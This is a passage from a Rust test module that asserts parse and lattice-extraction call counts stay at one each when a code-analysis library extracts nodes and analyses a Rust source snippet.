        assert!(!ext.nodes.is_empty());
        assert_eq!(
            test_counters::snapshot(),
            ParseCounts {
                ast_parse_calls: 1,
                extract_lattice_calls: 1,
                per_file_graph_builds: 1,
                workspace_lattice_extract_calls: 0,
            }
        );

        test_counters::reset();
        let analysis = analyze_code(CodeLang::Rust, rust_src).unwrap();
        assert_eq!(analysis.effects.len(), 1);
        assert_eq!(
            test_counters::snapshot(),
            ParseCounts {
                ast_parse_calls: 1,
                extract_lattice_calls: 1,
                per_file_graph_builds: 1,
                workspace_lattice_extract_calls: 0,
            }
        );
    }
}
